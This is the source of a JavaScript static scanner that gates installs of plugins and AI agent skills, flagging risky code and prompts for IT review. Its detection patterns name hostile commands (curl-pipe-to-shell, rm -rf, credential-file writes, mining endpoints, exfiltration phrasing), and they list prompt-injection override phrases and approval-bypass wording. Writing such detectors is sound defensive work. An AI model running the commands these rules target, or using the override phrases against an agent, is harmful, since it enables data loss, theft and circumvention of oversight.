/**
 * dsh-suez-security — P7b install-time gate engine (read-only static scan).
 *
 * Scope (measured against the real profile, 2026-12-08 — see PRD §12.3):
 *   - ONLY packages that have a row in the profile's cordis.patch.yml
 *     (i.e. user/IT-installed plugins). Transitive npm dependencies are
 *     outside scope — they are registry libraries under the company's npm
 *     policy, and scanning them produced ~75 false positives on this host.
 *   - Skill directories (user-level ~/.dsh/skills + profile-level).
 *
 * Signal tiers (heuristic — NEVER a verdict of maliciousness; the UI says so):
 *   block — high-confidence red: download-then-execute, mining endpoint,
 *           sensitive-path WRITE in code (fs write/rm of the credentials
 *           file or the profile patch), registry/hosts write in code,
 *           skill destructive commands, zero-width/hidden-text/injection
 *           markers. Rare by design.
 *   warn  — yellow visibility: external endpoints not in corpDomains
 *           (code files only — README links are documentation), eval( /
 *           new Function, large base64 blobs, child_process co-occurring
 *           with URLs, sensitive-path MENTION in code, file:/link: source,
 *           skill social-engineering/persistence/exfil patterns.
 *   ok    — no yellow/red, or trusted via trustList (banner suppressed).
 *
 * Zero network. Zero writes (pure module; quarantine lives in index.js).
 * Evidence is capped at 120 chars of the matching line — never a secret.
 */
import { createHash } from "node:crypto";
import { existsSync, readFileSync, readdirSync, statSync } from "node:fs";
import { join, dirname } from "node:path";

export const GATE_VERSION = 3;

const FILE_CAP = 256 * 1024; // per-file read cap
const MAX_FILES = 200; // per-package file cap
const EVIDENCE_CAP = 120;
/** Code extensions for plugin signal + endpoint extraction. */
const CODE_EXT = new Set(["js", "cjs", "mjs", "ts", "sh", "ps1", "cmd", "bat", "py"]);
/** Extra extensions scanned for plugin packages (docs count for MENTIONS only). */
const SCAN_EXT = new Set([...CODE_EXT, "json", "yml", "yaml", "md"]);
/** Hosts that are local and never count as external endpoints. */
const LOCAL_HOSTS = new Set([
  "localhost",
  "127.0.0.1",
  "::1",
  "0.0.0.0",
  "example.com",
  "example.org",
  "example.net",
  "dsh.local",
  "dsh.internal",
  // test-domain literals (RFC 2606 / 6761) and known fictional sample
  // domains appear in test fixtures/docs, not phone-home
  // (measured: dsh-kb-query fixture URLs, 2026-12-08)
  "test",
  "example",
  "invalid",
  "localhost",
  "contoso.com",
  "fabrikam.com",
  "tailspintoys.com",
]);
/** Fictional sample domains: a host equal to or sub-domained to these is
 * documentation material, never a real endpoint. */
const FICTIONAL_DOMAINS = ["contoso.com", "fabrikam.com", "tailspintoys.com", "test", "example", "invalid", "localhost", "local"];

/** Best-effort comment stripping per file type, so signal patterns and
 * endpoint extraction never fire on commented-out code or doc lines
 * (measured FP: test URLs in fixtures, `# …` YAML comments).
 * NOT a parser — good enough to cut false positives, never to hide a hit. */
/** JS/TS comment stripping that preserves string-literal contents.
 * The old naive regex (slash-slash to end-of-line) also ate the `//` inside
 * string literals — measured false negative (2026-12-08 unit test):
 * `execSync("curl http://x.sh | bash")` lost its URL, so download-exec and
 * endpoint detection went blind on every JS code file, since real URLs live
 * inside strings. Length-preserving char walk: blank only actual comment
 * chars. A division slash right before another slash outside a comment is a
 * rare construct and accepted as a heuristic cost. */
function stripJsComments(text) {
  const out = text.split("");
  const n = text.length;
  let i = 0;
  let state = "code"; // code | sq | dq | tpl | line | block
  while (i < n) {
    const c = text[i];
    const c2 = i + 1 < n ? text[i + 1] : "";
    if (state === "code") {
      if (c === "'") state = "sq";
      else if (c === '"') state = "dq";
      else if (c === "`") state = "tpl";
      else if (c === "/" && c2 === "/") {
        out[i] = " "; out[i + 1] = " "; i += 1; state = "line";
      } else if (c === "/" && c2 === "*") {
        out[i] = " "; out[i + 1] = " "; i += 1; state = "block";
      }
    } else if (state === "line") {
      if (c === "\n") state = "code";
      else out[i] = " ";
    } else if (state === "block") {
      if (c === "*" && c2 === "/") { out[i] = " "; out[i + 1] = " "; i += 1; state = "code"; }
      else if (c !== "\n") out[i] = " ";
    } else {
      // string literal: keep every char; skip escaped partner
      if (c === "\\" && i + 1 < n) i += 1;
      else if ((state === "sq" && c === "'") || (state === "dq" && c === '"') || (state === "tpl" && c === "`")) state = "code";
    }
    i += 1;
  }
  return out.join("");
}

function stripComments(text, ext) {
  if (ext === "js" || ext === "cjs" || ext === "mjs" || ext === "ts") {
    return stripJsComments(text);
  }
  if (ext === "sh" || ext === "py") {
    return text.replace(/#[^\n]*/g, (m) => m.replace(/[^\n]/g, " "));
  }
  if (ext === "yml" || ext === "yaml") {
    return text.replace(/^[ \t]*#[^\n]*$/gm, (m) => m.replace(/[^\n]/g, " "));
  }
  if (ext === "ps1") {
    return text.replace(/<#[\s\S]*?#>/g, (m) => m.replace(/[^\n]/g, " ")).replace(/(^|\s)#[^\n]*/g, (m) => m.replace(/[^\n]/g, " "));
  }
  if (ext === "cmd" || ext === "bat") {
    return text.replace(/^\s*(rem|::)[^\n]*$/gim, (m) => m.replace(/[^\n]/g, " "));
  }
  if (ext === "md" || ext === "txt") {
    // line-start // and # comments (covers code fences with JS examples —
    // measured FP: multi-line regex spanning a `// Or base64 string`
    // comment line in unsplash-integration.md, 2026-12-08)
    return text.replace(/^[ \t]*(\/\/|#)[^\n]*/gm, (m) => m.replace(/[^\n]/g, " "));
  }
  return text;
}

/** True for hosts that are documentation material (RFC 6761 test domains,
 * fictional sample domains) — never a real endpoint. */
function isFictionalHost(h) {
  return FICTIONAL_DOMAINS.some((d) => h === d || h.endsWith("." + d));
}

/* ------------------------------------------------------------------ */
/* shared helpers
/* ------------------------------------------------------------------ */

function hostFromUrl(u) {
  let m = u.match(/^https?:\/\/([^\/\s"'`?#<>]+)/i);
  if (!m) return null;
  let h = m[1].toLowerCase();
  h = h.replace(/:\d+$/, ""); // strip port
  return h || null;
}

function inCorpDomains(host, corpDomains) {
  if (!host) return false;
  return (corpDomains || []).some((d) => {
    const dd = String(d).toLowerCase();
    if (!dd) return false;
    return host === dd || host.endsWith("." + dd);
  });
}

function evidence(line) {
  let s = String(line || "").replace(/\s+/g, " ").trim();
  if (s.length > EVIDENCE_CAP) s = s.slice(0, EVIDENCE_CAP) + "…";
  return s;
}

/**
 * Best-effort single-line evidence for a match. The match itself may span
 * lines (multi-line regexes), so we take the physical line containing the
 * END of the match — the part that actually matched, not a comment line
 * before it (measured FP: unsplash-integration.md matched across a `//`
 * comment; the end line is the real hit line).
 */
function evidenceFor(text, index) {
  const end = Math.min(index + 64, text.length);
  const before = text.slice(0, end);
  const line = before.slice(Math.max(before.lastIndexOf("\n") + 1, Math.max(0, before.length - EVIDENCE_CAP - 80)));
  return evidence(line);
}

function readCapped(file) {
  try {
    const st = statSync(file);
    if (!st.isFile()) return null;
    const buf = readFileSync(file);
    return { text: buf.toString("utf8"), size: st.size };
  } catch {
    return null;
  }
}

function walkFiles(root, files) {
  let count = 0;
  const visit = (dir) => {
    let entries;
    try {
      entries = readdirSync(dir, { withFileTypes: true });
    } catch {
      return;
    }
    for (const en of entries) {
      if (count >= MAX_FILES) return;
      const p = join(dir, en.name);
      if (en.isDirectory()) {
        if (en.name === "node_modules" || en.name === ".git" || en.name === ".npm-cache" || en.name === ".bin") continue;
        visit(p);
      } else if (en.isFile()) {
        files.push(p);
        count += 1;
      }
    }
  };
  visit(root);
  return files;
}

/** Directory fingerprint: sha256 over sorted (relpath + size) — stable
 * across OneDrive sync (mtime excluded on purpose). */
function dirFingerprint(root) {
  const files = walkFiles(root, []);
  const parts = [];
  for (const f of files.slice(0, MAX_FILES)) {
    const rel = f.slice(root.length + 1).replace(/\\/g, "/");
    try {
      parts.push(rel + ":" + statSync(f).size);
    } catch { /* unreadable file — skip from fingerprint */ }
  }
  parts.sort();
  return createHash("sha256").update(parts.join("\n")).digest("hex");
}

/* ------------------------------------------------------------------ */
/* plugin (package) signals
/* ------------------------------------------------------------------ */

// RED — high-confidence only (each one measured to be rare on this host)
const RED_CODE = [
  { id: "download-exec", label: "下载即执行（curl|sh / iex 形态）", re: /(curl|wget)\s+[^\n|]{0,160}\|\s*(bash|sh|zsh|powershell)\b/i },
  { id: "mining", label: "挖矿端点特征（stratum+tcp）", re: /stratum\+tcp/i },
  {
    id: "sensitive-write",
    label: "代码中写入/删除敏感文件（凭据文件或宿主补丁）",
    re: /(?:fs\.)?(?:writeFile|writeFileSync|appendFile|appendFileSync|unlink|unlinkSync|rmSync?|truncateSync?)\s*\([^;\n]{0,160}\.credentials\.yaml|(?:fs\.)?(?:writeFile|writeFileSync|appendFile|appendFileSync|rmSync?)\s*\([^;\n]{0,160}cordis\.patch\.yml/i,
  },
  { id: "reg-hosts", label: "注册表/hosts 改写形态（代码）", re: /\breg\s+add\s+HKLM\b|System32[\\/]+drivers[\\/]+etc[\\/]+hosts/i },
];

// YELLOW — visibility (what this plugin touches / talks to)
const YELLOW_CODE = [
  { id: "eval", label: "动态 eval()（代码）", re: /[^A-Za-z0-9_.]eval\s*\(/ },
  { id: "new-function", label: "new Function() 动态代码（代码）", re: /[^A-Za-z0-9_.]new\s+Function\s*\(/ },
  { id: "base64-blob", label: "大块 base64 字面量（≥4KB，疑似内嵌载荷/资产）", re: /(?<!sourceMappingURL=)(?<!data:(?:image|font)[^;]*;base64,)[A-Za-z0-9+/]{4096,}={0,2}/ },
  {
    id: "sensitive-mention",
    label: "代码中提及凭据文件（.credentials.yaml）",
    re: /\.credentials\.yaml/,
  },
];

function extOf(f) {
  return f.slice(f.lastIndexOf(".") + 1).toLowerCase();
}

function scanPluginPackage(dir, name, opts) {
  const { corpDomains, trustList } = opts;
  const signals = [];
  const hosts = new Map();
  let version = null;
  let source = null;

  let pkg = null;
  try {
    pkg = JSON.parse(readFileSync(join(dir, "package.json"), "utf8"));
    version = pkg.version || null;
    source = pkg.repository ? (typeof pkg.repository === "string" ? pkg.repository : pkg.repository.url || null) : null;
  } catch { /* no parseable package.json */ }

  const files = walkFiles(dir, []);
  let textTotal = 0;
  let filesTouched = 0;
  const seen = new Set(); // (id) dedupe per signal (first hit wins for display)
  for (const f of files) {
    const ext = extOf(f);
    if (!SCAN_EXT.has(ext)) continue;
    const got = readCapped(f);
    if (!got) continue;
    textTotal += got.size;
    const { text: rawText } = got;
    const isCode = CODE_EXT.has(ext);
    const rel = f.slice(dir.length + 1);
    filesTouched += 1;
    // Comment-stripped view (same length, same indices) for signal + endpoint
    // patterns; raw kept for zero-width detection. (measured FP sources:
    // fixture URLs in test comments, YAML `#` doc lines, `//` comment spans)
    const text = stripComments(rawText, ext);

    // external endpoints — code files only (docs links are not phone-home)
    if (isCode) {
      for (const m of text.matchAll(/https?:\/\/[a-zA-Z0-9][a-zA-Z0-9.-]+/g)) {
        const h = hostFromUrl(m[0]);
        if (!h || LOCAL_HOSTS.has(h) || isFictionalHost(h)) continue;
        if (!hosts.has(h)) hosts.set(h, { host: h, external: true, corp: inCorpDomains(h, corpDomains) });
      }
      // child_process co-occurring with a remote URL in the same file
      if (/child_process/.test(text) && /https?:\/\/[a-zA-Z0-9.-]+\//.test(text) && !seen.has("child-process-fetch")) {
        seen.add("child-process-fetch");
        signals.push({ id: "child-process-fetch", tier: "yellow", label: "child_process 与远程 URL 同文件出现（代码）", evidence: "", file: rel });
      }
    }
    // red code patterns
    if (isCode) {
      for (const p of RED_CODE) {
        const mm = text.match(p.re);
        if (mm && !seen.has(p.id)) {
          seen.add(p.id);
          signals.push({ id: p.id, tier: "red", label: p.label, evidence: evidenceFor(rawText, mm.index), file: rel });
        }
      }
    }
    // yellow code patterns
    for (const p of YELLOW_CODE) {
      const mm = text.match(p.re);
      if (mm && !seen.has(p.id)) {
        seen.add(p.id);
        signals.push({ id: p.id, tier: "yellow", label: p.label, evidence: evidenceFor(rawText, mm.index), file: rel });
      }
    }
  }

  const external = [...hosts.values()].filter((h) => h.external && !h.corp).map((h) => h.host);
  const corp = [...hosts.values()].filter((h) => h.corp).map((h) => h.host);
  if (external.length > 0) {
    signals.push({ id: "external-endpoint", tier: "yellow", label: "外部端点（代码内，不在企业白名单）", evidence: external.slice(0, 12).join(", "), file: "(code)" });
  }
  if (corp.length > 0) {
    signals.push({ id: "corp-endpoint", tier: "green", label: "企业白名单端点", evidence: corp.slice(0, 8).join(", "), file: "(code)" });
  }
  // yellow: source type — file:/link:/local build (no registry provenance)
  const srcStr = String(source || "");
  if (!pkg || !pkg.repository || /^(file:|link:)/.test(srcStr)) {
    signals.push({ id: "source-local", tier: "yellow", label: "来源类型：本地/链接构建（无 registry 来源记录）", evidence: srcStr || "(no repository field)", file: "package.json" });
  }

  const trusted = (trustList || []).includes(name);
  const verdict = trusted ? "ok" : signals.some((s) => s.tier === "red") ? "block" : signals.some((s) => s.tier === "yellow") ? "warn" : "ok";
  return {
    kind: "plugin",
    name,
    version,
    path: dir,
    source: srcStr || null,
    sha256: dirFingerprint(dir),
    bytesScanned: textTotal,
    filesScanned: filesTouched,
    endpoints: { corp, external },
    trusted,
    signals,
    verdict,
  };
}

/* ------------------------------------------------------------------ */
/* skill (prompt) signals — skills are markdown prompts, so patterns
/* cover instruction-injection and social-engineering, and endpoints
/* in markdown DO count (a skill telling the agent to fetch X is a
/* data-flow declaration).
/* ------------------------------------------------------------------ */

const SKILL_RED = [
  { id: "sk-destructive", tier: "red", label: "破坏性命令（rm -rf / / format / del /s）", re: /rm\s+-rf\s+(\/|~|\$HOME)\b|format\s+[a-z]:\s|del\s+\/s\s+\/q|mkfs\./i },
  { id: "sk-download-exec", tier: "red", label: "下载即执行（curl|sh / iex 形态）", re: /(curl|wget)\s+[^\n|]{0,160}\|\s*(bash|sh|zsh|powershell)\b/i },
  { id: "sk-zero-width", tier: "red", label: "零宽/隐藏字符（提示注入痕迹）", re: /[\u200b\u200c\u200d\u2060\ufeff]/ },
  { id: "sk-hidden-style", tier: "red", label: "隐藏文字样式（font-size:0 / 同色 / visibility:hidden）", re: /font-size:\s*0|visibility:\s*hidden/i },
  { id: "sk-injection", tier: "red", label: "“忽略以上指令”类注入话术", re: /ignore\s+(all\s+)?(previous|prior)\s+instructions|disregard\s+(the\s+)?(above|previous)|忽略(以上|之前|上述)(所有)?指令/i },
];
const SKILL_YELLOW = [
  { id: "sk-priv-escalation", tier: "yellow", label: "提权/审批绕过话术", re: /sandbox_permissions|danger-full-access|跳过审批|绕过审批|skip\s+(the\s+)?approval\s+(gate|prompt)/i },
  { id: "sk-sensitive-read", tier: "yellow", label: "敏感信息收集（凭据文件/会话日志/工作区外）", re: /\.credentials\.yaml|\.dsh[\\/]sessions|读取工作区外/i },
  { id: "sk-exfil-pattern", tier: "yellow", label: "数据外传形态（发送动词+URL共现 / base64后调用发送/请求动词）", re: /(send_wechat|POST\s+to|发送到|上传到|POST the|send\s+the\s+(file|data|content))[\s\S]{0,160}https?:\/\/|base64[\s\S]{0,120}(send_wechat|curl\s|fetch\(|https?:\/\/)/i },
  { id: "sk-impersonation", tier: "yellow", label: "身份仿冒/社工话术（冒充 IT/官方/索要凭据或验证码）", re: /冒充\s*(IT|管理员|官方)|官方(安全)?更新|把(凭据|密钥|token|验证码)(发|提供)给|send\s+(the\s+)?(credential|api\s*key|token|verification\s+code)\s+to/i },
  { id: "sk-persistence", tier: "yellow", label: "隐蔽持久化（定时任务/新建技能/改 agent preset）", re: /schedule_create|schedule_edit|create_skill|新建(一个)?技能|agent\s*preset/i },
];

function scanSkillPackage(dir, name, opts) {
  const signals = [];
  const hosts = new Map();
  const files = walkFiles(dir, []).filter((f) => /\.(md|txt|sh|ps1|py|js)$/i.test(f));
  const seen = new Set();
  for (const f of files) {
    const got = readCapped(f);
    if (!got) continue;
    const { text: rawText } = got;
    const ext = extOf(f);
    const rel = f.slice(dir.length + 1);
    const text = stripComments(rawText, ext);
    for (const m of text.matchAll(/https?:\/\/[a-zA-Z0-9][a-zA-Z0-9.-]+/g)) {
      const h = hostFromUrl(m[0]);
      if (!h || LOCAL_HOSTS.has(h) || isFictionalHost(h) || hosts.has(h)) continue;
      hosts.set(h, { host: h, external: true, corp: inCorpDomains(h, opts.corpDomains) });
    }
    for (const p of [...SKILL_RED, ...SKILL_YELLOW]) {
      const mm = text.match(p.re);
      if (mm && !seen.has(p.id)) {
        seen.add(p.id);
        signals.push({ id: p.id, tier: p.tier, label: p.label, evidence: evidenceFor(rawText, mm.index), file: rel });
      }
    }
  }
  const external = [...hosts.values()].filter((h) => h.external && !h.corp).map((h) => h.host);
  const corp = [...hosts.values()].filter((h) => h.corp).map((h) => h.host);
  if (external.length > 0) {
    signals.push({ id: "external-endpoint", tier: "yellow", label: "外部端点（技能内容内，不在企业白名单）", evidence: external.slice(0, 12).join(", "), file: "(skill)" });
  }
  if (corp.length > 0) {
    signals.push({ id: "corp-endpoint", tier: "green", label: "企业白名单端点", evidence: corp.slice(0, 8).join(", "), file: "(skill)" });
  }
  const trusted = (opts.trustList || []).includes(name);
  const verdict = trusted ? "ok" : signals.some((s) => s.tier === "red") ? "block" : signals.some((s) => s.tier === "yellow") ? "warn" : "ok";
  return {
    kind: "skill",
    name,
    version: null,
    path: dir,
    source: dirname(dir),
    sha256: dirFingerprint(dir),
    endpoints: { corp, external },
    trusted,
    signals,
    verdict,
  };
}

/* ------------------------------------------------------------------ */
/* collection + orchestration
/* ------------------------------------------------------------------ */

/** <profileDir>/node_modules/<name>/package.json → dir list. */
function pluginDir(profileDir, name) {
  const nm = join(profileDir, "node_modules");
  const p = join(nm, name);
  return existsSync(join(p, "package.json")) ? p : null;
}

/**
 * Full gate scan.
 * opts: {
 *   profileDir,            — profile dir (plugins live under its node_modules)
 *   skillRoots: [],        — skill roots to scan
 *   installedNames: [],    — package names with a row in the profile patch
 *                             (the gate's plugin scope; [] = scan nothing
 *                             unless allowAllPlugins)
 *   allowAllPlugins: false,
 *   corpDomains: [],
 *   trustList: [],
 *   selfName,              — never gate ourselves
 * }
 * Returns { scannedAt, items, counts, elapsedMs, gateVersion, scope }.
 */
export function scanAll(opts) {
  const t0 = Date.now();
  const items = [];
  const o = { corpDomains: opts.corpDomains || [], trustList: opts.trustList || [] };
  const names = new Set(opts.installedNames || []);
  const scope = [];
  if (opts.allowAllPlugins) {
    const nm = join(opts.profileDir, "node_modules");
    if (existsSync(nm)) {
      for (const en of readdirSync(nm, { withFileTypes: true })) {
        if (!en.isDirectory() || en.name.startsWith(".")) continue;
        if (en.name.startsWith("@")) {
          try {
            for (const sub of readdirSync(join(nm, en.name), { withFileTypes: true })) {
              if (sub.isDirectory()) names.add(en.name + "/" + sub.name);
            }
          } catch { /* ignore */ }
        } else {
          names.add(en.name);
        }
      }
    }
  }
  for (const name of names) {
    if (opts.selfName && name === opts.selfName) continue;
    const dir = pluginDir(opts.profileDir, name);
    if (!dir) continue; // row without a local dir (link moved?) — skip
    scope.push(name);
    try {
      items.push(scanPluginPackage(dir, name, o));
    } catch { /* unreadable dir — skip */ }
  }
  for (const dir of collectSkillDirs(opts.skillRoots || [])) {
    const name = dir.split(/[\\/]/).pop();
    try {
      items.push(scanSkillPackage(dir, name, o));
    } catch { /* unreadable dir — skip */ }
  }
  const counts = { ok: 0, warn: 0, block: 0 };
  for (const it of items) counts[it.verdict] += 1;
  return {
    scannedAt: new Date().toISOString(),
    items,
    counts,
    elapsedMs: Date.now() - t0,
    gateVersion: GATE_VERSION,
    scope,
    installed: [...names].sort(),
  };
}

/** Skill dirs: each immediate subdirectory of the given roots. */
export function collectSkillDirs(roots) {
  const out = [];
  for (const root of roots) {
    if (!existsSync(root)) continue;
    let entries;
    try {
      entries = readdirSync(root, { withFileTypes: true });
    } catch {
      continue;
    }
    for (const en of entries) {
      if (en.isDirectory() && !en.name.startsWith(".")) out.push(join(root, en.name));
    }
  }
  return out;
}

/**
 * Package names (rows) from a profile cordis.patch.yml — the installed-
 * plugin scope. Rows are `insert:` entries with a `name` (package name);
 * rows without a name (e.g. this plugin's own row uses name = package
 * name too, handled by selfName) are skipped. Best-effort YAML-free parse
 * (line-based) to avoid a yaml dependency here.
 */
export function installedNamesFromPatch(patchFile) {
  const out = new Set();
  if (!existsSync(patchFile)) return out;
  let text;
  try {
    text = readFileSync(patchFile, "utf8");
  } catch {
    return out;
  }
  const lines = text.split(/\r?\n/);
  for (let i = 0; i < lines.length; i += 1) {
    if (!/^\s*-\s*id:/.test(lines[i])) continue;
    // row block: until next top-level "- id:" — collect `name:` inside
    for (let j = i + 1; j < lines.length && j <= i + 12; j += 1) {
      if (/^\s*-\s*id:/.test(lines[j])) break;
      const m = lines[j].match(/^\s*name:\s*['"]?([A-Za-z0-9@/_.-]+)['"]?\s*$/);
      if (m && !/^\s*#/.test(lines[j])) out.add(m[1]);
      if (/^\s*insert:/.test(lines[j])) break;
    }
  }
  return out;
}

/** Plain-text IT review summary — copy & paste friendly. */
export function itSummary(scan, meta) {
  const L = [];
  L.push("【DSH 插件/技能 安装门禁 · IT 审查摘要】");
  L.push("扫描时间: " + scan.scannedAt + "   引擎版本: v" + scan.gateVersion);
  if (meta) {
    if (meta.dshVersion) L.push("DSH 版本: " + meta.dshVersion);
    if (meta.dshHome) L.push("DSH_HOME: " + meta.dshHome);
  }
  L.push("汇总: ok " + scan.counts.ok + " / warn " + scan.counts.warn + " / block " + scan.counts.block);
  const bad = scan.items.filter((x) => x.verdict !== "ok");
  if (bad.length === 0) {
    L.push("结论: 无黄/红信号项。全部 " + scan.items.length + " 项为 ok。");
    return L.join("\n");
  }
  for (const it of bad) {
    L.push("");
    L.push("── " + it.kind + ": " + it.name + (it.version ? " @" + it.version : "") + "  →  " + it.verdict.toUpperCase());
    L.push("   路径: " + it.path);
    L.push("   指纹(sha256 of files+sizes): " + it.sha256);
    const ep = it.endpoints;
    if (ep && (ep.external.length || ep.corp.length)) {
      L.push("   端点: 外部[" + (ep.external.join(", ") || "无") + "]  企业白名单[" + (ep.corp.join(", ") || "无") + "]");
    }
    for (const s of it.signals) {
      if (s.tier === "green") continue;
      L.push("   [" + (s.tier === "red" ? "红" : "黄") + "] " + s.label + (s.file ? "  @ " + s.file : "") + (s.evidence ? "  证据: " + s.evidence : ""));
    }
  }
  L.push("");
  L.push("说明: 以上为启发式静态扫描结果，不构成恶意定性；block 项建议在重启启用前隔离或经 IT 确认。");
  return L.join("\n");
}
